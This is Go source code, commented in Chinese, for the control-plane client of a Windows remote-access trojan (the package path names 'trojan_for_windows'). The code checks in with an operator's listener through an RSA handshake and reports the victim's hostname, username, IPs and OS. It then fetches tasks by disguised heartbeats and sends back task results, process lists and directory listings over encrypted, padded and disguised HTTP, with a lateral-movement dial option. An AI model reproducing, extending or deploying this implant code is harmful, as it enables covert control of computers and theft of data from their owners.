package core

import (
	"bytes"
	"crypto/hmac"
	"crypto/rand"
	"encoding/binary"
	"encoding/hex"
	"encoding/json"
	"errors"
	"fmt"
	"io"
	"net/http"
	"sync"
	"sync/atomic"
	"time"

	"trojan_for_windows/config"
	"trojan_for_windows/profile"
	"trojan_for_windows/tools"
)

// 控制面 v2 错误分类：主循环据此决定退避还是重新握手。
var (
	ErrReauth    = errors.New("control-plane session invalid")
	ErrTransient = errors.New("control-plane transient error")
	ErrNoSession = errors.New("control-plane session not established")
)

// Hostinfo 是上线时上报的主机信息（JSON 字段与服务端 model.HostInfo 对齐）。
type Hostinfo struct {
	Id              string `json:"id"`
	Hostname        string `json:"hostname"`
	Username        string `json:"username"`
	OsVersion       string `json:"os_version"`
	OsType          string `json:"os_type"`
	Cpu             string `json:"cpu"`
	LocalIp         string `json:"local_ip"`
	RemoteIp        string `json:"remote_ip"`
	CodeType        string `json:"code_type"`
	SleepTime       string `json:"sleep_time"`
	AliveTime       int64  `json:"alive_time"`
	Remark          string `json:"remark"`
	Current_Process string `json:"current_process"`
	Caps            string `json:"caps"`
	BeaconId        string `json:"beacon_id"`
	JitterPercent   int    `json:"jitter_percent"`
}

// TaskHost 是服务端下发的任务。
type TaskHost struct {
	Id          string `json:"id"`
	Type        string `json:"type"`
	Time        int64  `json:"time"`
	TaskContent string `json:"task_content"`
}

// TaskRst 是任务结果。
// Sleep 携带上报时的基础 sleep，服务端据此刷新在线判定余量
// （尤其是 0x002 把 sleep 调大后，避免主机被误判离线）。
type TaskRst struct {
	Id     string `json:"id"`
	Time   int64  `json:"time"`
	Result string `json:"result"`
	Sleep  int    `json:"sleep,omitempty"`
}

// sealedPayload 是 GCM 明文里的统一信封。
type sealedPayload struct {
	TS int64           `json:"ts"`
	D  json.RawMessage `json:"d,omitempty"`
}

type session struct {
	key      []byte
	beaconID string
}

var (
	sessionMu     sync.RWMutex
	activeSession *session

	controlClientOnce sync.Once
	controlClient     *http.Client

	pendingMu      sync.Mutex
	pendingResults []TaskRst
	// lostResults 存被丢弃结果的「丢失回执」。回执带原任务令牌，
	// 上报后能落到对应任务行上：操作员看到的是失败，而不是永远没有结果。
	lostResults []TaskRst

	respNonceMu sync.Mutex
	respNonces  = make(map[string]time.Time)

	beaconIDOnce  sync.Once
	beaconIDCache string

	outFlag    atomic.Bool
	sleepValue int64
)

const (
	handshakeMagic   = byte(0x02)
	rehandshakeHdr   = "X-VB-Rehandshake"
	maxPendingResult = 64
	// maxLostResult 是丢失回执的上限：回执自己也会堆积，
	// 满了同样丢最老的一条（此时控制面已长时间不可达）。
	maxLostResult = 64
	// lostResultNotice 是丢失回执的正文。
	lostResultNotice = "结果丢失：本地结果队列已满，该任务的结果未能上报"
	// payloadSaltLen 是载荷标识的字节长度（16 字节，编译期随机生成）。
	payloadSaltLen = 16
	// payloadKeyLen 是载荷密钥的字节长度（32 字节，由监听器秘密派生）。
	payloadKeyLen = 32
)

func init() {
	sleepValue = int64(config.PROFILE.SleepSeconds)
}

// CurrentBeaconID 返回本机稳定 beacon_id（进程内缓存，避免每次任务重复枚举网卡）。
func CurrentBeaconID() string {
	beaconIDOnce.Do(func() {
		beaconIDCache = config.PROFILE.BeaconID(config.BEACON_SALT)
	})
	return beaconIDCache
}

// CurrentSleep 返回当前基础 sleep（0x002 可改）。
func CurrentSleep() int {
	v := atomic.LoadInt64(&sleepValue)
	if v < 1 {
		return 1
	}
	return int(v)
}

// SetSleep 更新基础 sleep，最小 1 秒。
func SetSleep(sec int) {
	if sec < 1 {
		sec = 1
	}
	atomic.StoreInt64(&sleepValue, int64(sec))
}

// OutRequested 返回是否收到下线任务。
func OutRequested() bool { return outFlag.Load() }

func setSession(s *session) {
	sessionMu.Lock()
	activeSession = s
	sessionMu.Unlock()
}

func currentSession() (*session, bool) {
	sessionMu.RLock()
	defer sessionMu.RUnlock()
	if activeSession == nil || len(activeSession.key) == 0 {
		return nil, false
	}
	return activeSession, true
}

func controlHTTPClient() *http.Client {
	controlClientOnce.Do(func() {
		controlClient = config.PROFILE.Client(config.YUN)
		if config.LATERAL.Enabled {
			if tr, ok := controlClient.Transport.(*http.Transport); ok {
				tr.DialContext = lateralDialContext
				tr.Proxy = nil
			}
		}
	})
	return controlClient
}

func be64(v int64) []byte {
	buf := make([]byte, 8)
	binary.BigEndian.PutUint64(buf, uint64(v))
	return buf
}

func aad(op, dir, beaconID string) []byte {
	return []byte("vb2|" + op + "|" + dir + "|" + beaconID)
}

func marshalSealed(ts int64, data any) ([]byte, error) {
	var raw json.RawMessage
	if data != nil {
		b, err := json.Marshal(data)
		if err != nil {
			return nil, err
		}
		raw = b
	}
	return json.Marshal(sealedPayload{TS: ts, D: raw})
}

// envelope 合成控制面请求体：信封字段 + 编译期固化的请求伪装字段。
//
// 伪装字段与信封字段同名时跳过——监听器按字段名解析信封，冲突会让数据取错。
func envelope(userField, dataField, data string) []byte {
	fields := map[string]string{userField: "test", dataField: data}
	for k, v := range config.PROFILE.RequestExtraFields {
		if k == userField || k == dataField {
			continue
		}
		fields[k] = v
	}
	body, _ := json.Marshal(fields)
	return body
}

func responseDataField(body []byte) (string, error) {
	var m map[string]json.RawMessage
	if err := json.Unmarshal(body, &m); err != nil {
		return "", err
	}
	raw, ok := m[config.PROFILE.ResponseDataField]
	if !ok {
		return "", nil
	}
	var s string
	if err := json.Unmarshal(raw, &s); err != nil {
		return "", err
	}
	return s, nil
}

type rawResponse struct {
	Status int
	Header http.Header
	Body   []byte
}

func doRaw(method, url string, headers map[string]string, body []byte) (*rawResponse, error) {
	var reader io.Reader
	if body != nil {
		reader = bytes.NewReader(body)
	}
	req, err := http.NewRequest(method, url, reader)
	if err != nil {
		return nil, fmt.Errorf("%w: %v", ErrTransient, err)
	}
	config.PROFILE.ApplyHeaders(req)
	for k, v := range headers {
		req.Header.Set(k, v)
	}
	resp, err := controlHTTPClient().Do(req)
	if err != nil {
		return nil, fmt.Errorf("%w: %v", ErrTransient, err)
	}
	defer resp.Body.Close()
	data, err := io.ReadAll(resp.Body)
	if err != nil {
		return nil, fmt.Errorf("%w: read body: %v", ErrTransient, err)
	}
	return &rawResponse{Status: resp.StatusCode, Header: resp.Header, Body: data}, nil
}

// suffixPool 按控制面操作取对应的 URI 后缀池。
func suffixPool(op string) []string {
	switch op {
	case "alive":
		return config.PROFILE.AliveSuffixes
	case "heartbeat":
		return config.PROFILE.HeartbeatSuffixes
	case "result":
		return config.PROFILE.ResultSuffixes
	case "process":
		return config.PROFILE.ProcessSuffixes
	case "filedir":
		return config.PROFILE.FileDirSuffixes
	}
	return nil
}

// controlURL 拼出控制面 URL，并按操作随机追加一个路由后缀。
func controlURL(op, route string) string {
	return config.PROFILE.URLWithSuffix(config.SERVER, config.PORT, config.YUN, route, suffixPool(op))
}

// controlRequest 构造一次控制面请求的 method、URL 与请求体。
//
// 心跳在 GET 形态下把上行密封数据放进 query 参数（无请求体）；编码后长度
// 超过上限时回落 POST——GET 的 URL 长度有限，超长必然被中间设备截断。
func controlRequest(op, route string, blob []byte) (string, string, []byte) {
	encoded := config.PROFILE.Encode(blob)
	url := controlURL(op, route)
	if op == "heartbeat" && config.PROFILE.HeartbeatMethodGET {
		if len(encoded) <= profile.MaxGetQueryLength {
			return "GET", config.PROFILE.URLWithQuery(url, config.PROFILE.HeartbeatQueryField, encoded), nil
		}
	}
	return config.PROFILE.Method, url, envelope(config.PROFILE.RequestUserField, config.PROFILE.RequestDataField, encoded)
}

// Handshake 执行 RSA-OAEP 两阶段上线。
func Handshake() error {
	key := make([]byte, 32)
	if _, err := rand.Read(key); err != nil {
		return err
	}
	beaconID := CurrentBeaconID()
	idRaw, err := hex.DecodeString(beaconID)
	if err != nil {
		return fmt.Errorf("beacon_id 非法：%w", err)
	}
	ts := time.Now().Unix()
	nonce := make([]byte, 16)
	if _, err := rand.Read(nonce); err != nil {
		return err
	}
	// 载荷身份：编译期写入的载荷标识与载荷密钥（监听器秘密只在监听器本地，
	// 不进载荷）。握手带上载荷标识与载荷证明，监听器据此确认客户端是
	// 我发出去的那份载荷，而不是任何拿到载荷副本的一方。
	saltRaw, err := hex.DecodeString(config.PAYLOAD_SALT)
	if err != nil {
		return fmt.Errorf("载荷标识非法：%w", err)
	}
	if len(saltRaw) != payloadSaltLen {
		return fmt.Errorf("载荷标识非法：长度 %d，期望 %d（载荷未经监听器编译）", len(saltRaw), payloadSaltLen)
	}
	payloadKey, err := hex.DecodeString(config.PAYLOAD_KEY)
	if err != nil {
		return fmt.Errorf("载荷密钥非法：%w", err)
	}
	if len(payloadKey) != payloadKeyLen {
		return fmt.Errorf("载荷密钥非法：长度 %d，期望 %d（载荷未经监听器编译）", len(payloadKey), payloadKeyLen)
	}
	material := make([]byte, 0, 1+8+16+32+16+payloadSaltLen+payloadKeyLen)
	material = append(material, handshakeMagic)
	material = append(material, be64(ts)...)
	material = append(material, nonce...)
	material = append(material, key...)
	material = append(material, idRaw...)
	material = append(material, saltRaw...)
	material = append(material, tools.PayloadProof(payloadKey,
		tools.PayloadProofMaterial(ts, nonce, idRaw, key))...)
	ct, err := tools.RSAEncryptOAEP(config.RSA_PUBLIC_KEY, material)
	if err != nil {
		return fmt.Errorf("RSA 握手加密失败：%w", err)
	}
	body := envelope(config.PROFILE.RequestUserField, config.PROFILE.RequestDataField, config.PROFILE.Encode(ct))
	headers := map[string]string{
		config.PROFILE.CryptoIDHeader:        beaconID,
		config.PROFILE.CryptoHandshakeHeader: "rsa",
	}
	resp, err := doRaw(config.PROFILE.Method, controlURL("alive", config.API[0]), headers, body)
	if err != nil {
		return err
	}
	if resp.Status != config.PROFILE.StatusOK {
		return fmt.Errorf("%w: handshake status %d", ErrTransient, resp.Status)
	}
	dataField, err := responseDataField(resp.Body)
	if err != nil {
		return fmt.Errorf("%w: handshake response: %v", ErrTransient, err)
	}
	proof, err := config.PROFILE.Decode(dataField)
	if err != nil {
		return fmt.Errorf("%w: handshake proof decode: %v", ErrTransient, err)
	}
	proofMaterial := append([]byte("vb2-getlive"), be64(ts)...)
	proofMaterial = append(proofMaterial, nonce...)
	proofMaterial = append(proofMaterial, idRaw...)
	if !hmac.Equal(proof, tools.HMACProof(key, proofMaterial)) {
		return fmt.Errorf("%w: handshake proof mismatch", ErrTransient)
	}
	setSession(&session{key: key, beaconID: beaconID})
	if err := SendAlive(); err != nil {
		setSession(nil)
		return err
	}
	return nil
}

// SendAlive 上报主机信息，完成第二阶段上线。
func SendAlive() error {
	host := GetHostInfo()
	payload, err := marshalSealed(time.Now().Unix(), host)
	if err != nil {
		return err
	}
	_, err = sendControl("alive", config.API[0], payload)
	return err
}

// sendControl 发送一次带会话的密封请求，返回服务端密封响应里的 d 字段。
func sendControl(op, route string, sealed []byte) (json.RawMessage, error) {
	s, ok := currentSession()
	if !ok {
		return nil, ErrNoSession
	}
	framed, err := tools.PadFrame(sealed, config.PROFILE.PaddingMaxBytes)
	if err != nil {
		return nil, err
	}
	blob, err := tools.SealGCM(s.key, framed, aad(op, "req", s.beaconID))
	if err != nil {
		return nil, err
	}
	method, url, body := controlRequest(op, route, blob)
	headers := map[string]string{config.PROFILE.CryptoIDHeader: s.beaconID}
	resp, err := doRaw(method, url, headers, body)
	if err != nil {
		return nil, err
	}
	if resp.Header.Get(rehandshakeHdr) == "1" || resp.Status == config.PROFILE.StatusInvalidSession {
		return nil, ErrReauth
	}
	if resp.Status != config.PROFILE.StatusOK {
		return nil, fmt.Errorf("%w: status %d", ErrTransient, resp.Status)
	}
	dataField, err := responseDataField(resp.Body)
	if err != nil {
		return nil, fmt.Errorf("%w: response envelope: %v", ErrTransient, err)
	}
	if dataField == "" {
		return nil, nil
	}
	responseBlob, err := config.PROFILE.Decode(dataField)
	if err != nil {
		return nil, fmt.Errorf("%w: response decode: %v", ErrTransient, err)
	}
	plain, err := tools.OpenGCM(s.key, responseBlob, aad(op, "resp", s.beaconID))
	if err != nil {
		return nil, fmt.Errorf("%w: response decrypt: %v", ErrTransient, err)
	}
	if !responseNonceFresh(responseBlob[:12]) {
		return nil, fmt.Errorf("%w: response replay", ErrTransient)
	}
	plain, err = tools.UnpadFrame(plain, config.PROFILE.PaddingMaxBytes)
	if err != nil {
		return nil, fmt.Errorf("%w: response padding: %v", ErrTransient, err)
	}
	var sealedResp sealedPayload
	if err := json.Unmarshal(plain, &sealedResp); err != nil {
		return nil, fmt.Errorf("%w: response json: %v", ErrTransient, err)
	}
	skew := int64(config.PROFILE.TimestampSkewSeconds)
	if skew > 0 {
		now := time.Now().Unix()
		if sealedResp.TS < now-skew || sealedResp.TS > now+skew {
			return nil, fmt.Errorf("%w: response timestamp out of window", ErrTransient)
		}
	}
	return sealedResp.D, nil
}

// TimeSync 发送心跳并领取任务；无任务时返回 nil, nil。
func TimeSync() (*TaskHost, error) {
	payload, err := marshalSealed(time.Now().Unix(), nil)
	if err != nil {
		return nil, err
	}
	data, err := sendControl("heartbeat", config.API[1], payload)
	if err != nil {
		return nil, err
	}
	if len(data) == 0 {
		return nil, nil
	}
	var task TaskHost
	if err := json.Unmarshal(data, &task); err != nil {
		return nil, fmt.Errorf("任务解析失败：%w", err)
	}
	return &task, nil
}

// TaskRetInfo 上报任务结果；失败进入有界队列，等下一次心跳后重试。
func TaskRetInfo(newkey, rstInfo string, taskTime int64) string {
	return taskRetInfoWithSleep(newkey, rstInfo, taskTime, 0)
}

// TaskRetInfoSleep 用于 0x002：把新的基础 sleep 一并回传，服务端刷新在线余量。
func TaskRetInfoSleep(newkey, rstInfo string, taskTime int64, sleep int) string {
	return taskRetInfoWithSleep(newkey, rstInfo, taskTime, sleep)
}

func taskRetInfoWithSleep(newkey, rstInfo string, taskTime int64, sleep int) string {
	_ = newkey
	result := TaskRst{Time: taskTime, Result: rstInfo, Sleep: sleep}
	if err := sendResult(result); err != nil {
		enqueueResult(result)
	}
	return ""
}

func sendResult(result TaskRst) error {
	payload, err := marshalSealed(time.Now().Unix(), result)
	if err != nil {
		return err
	}
	_, err = sendControl("result", config.API[2], payload)
	return err
}

// enqueueResult 把结果压入待发队列。
//
// 队列满时丢掉最老的一条，并给被丢掉的那条补一张丢失回执：丢就丢了，
// 但操作员那边必须看到这条任务失败，而不是永远没有结果、也没有失败标记。
func enqueueResult(result TaskRst) {
	pendingMu.Lock()
	defer pendingMu.Unlock()
	if len(pendingResults) >= maxPendingResult {
		dropped := pendingResults[0]
		pendingResults = pendingResults[1:]
		// 没有令牌的结果（旧接口）没有可回写的任务行，回执无处落地。
		if dropped.Time != 0 {
			lostResults = append(lostResults, TaskRst{Time: dropped.Time, Result: lostResultNotice})
			if len(lostResults) > maxLostResult {
				lostResults = lostResults[1:]
			}
		}
	}
	pendingResults = append(pendingResults, result)
}

// FlushResults 在成功心跳后重发积压结果。
func FlushResults() {
	flushResultQueue(&pendingResults)
	flushResultQueue(&lostResults)
}

// flushResultQueue 顺序重发一个结果队列；首条发送失败就停下，等下一轮心跳再试。
//
// 发送前先把这条摘出队列：否则发送期间新到的结果会把队首顶掉，
// 那条没发出去的结果会被无声丢弃。
func flushResultQueue(queue *[]TaskRst) {
	for {
		pendingMu.Lock()
		if len(*queue) == 0 {
			pendingMu.Unlock()
			return
		}
		result := (*queue)[0]
		*queue = (*queue)[1:]
		pendingMu.Unlock()
		if err := sendResult(result); err != nil {
			// 发送失败放回队首，等下一轮重试。
			pendingMu.Lock()
			*queue = append([]TaskRst{result}, *queue...)
			pendingMu.Unlock()
			return
		}
	}
}

// responseNonceFresh 检查响应 nonce 是否首次出现，拒绝重放的旧响应。
func responseNonceFresh(nonce []byte) bool {
	if len(nonce) < 12 {
		return false
	}
	key := string(nonce[:12])
	now := time.Now()
	ttl := time.Duration(config.PROFILE.TimestampSkewSeconds) * time.Second
	if ttl <= 0 {
		ttl = 5 * time.Minute
	}
	respNonceMu.Lock()
	defer respNonceMu.Unlock()
	for k, exp := range respNonces {
		if now.After(exp) {
			delete(respNonces, k)
		}
	}
	if _, exists := respNonces[key]; exists {
		return false
	}
	if len(respNonces) >= 4096 {
		for k := range respNonces {
			delete(respNonces, k)
			break
		}
	}
	respNonces[key] = now.Add(ttl)
	return true
}

// SendInfo 兼容旧调用点：API[2] 结果、API[3] 进程、API[5] 目录。
func SendInfo(newkey string, path string, data string) {
	_ = newkey
	switch path {
	case config.API[2]:
		if err := sendResult(TaskRst{Result: data}); err != nil {
			enqueueResult(TaskRst{Result: data})
		}
	case config.API[3]:
		payload, err := marshalSealed(time.Now().Unix(), data)
		if err == nil {
			_, _ = sendControl("process", config.API[3], payload)
		}
	case config.API[5]:
		payload, err := marshalSealed(time.Now().Unix(), data)
		if err == nil {
			_, _ = sendControl("filedir", config.API[5], payload)
		}
	}
}

// markOut 由 0x001 调用。
func markOut() { outFlag.Store(true) }
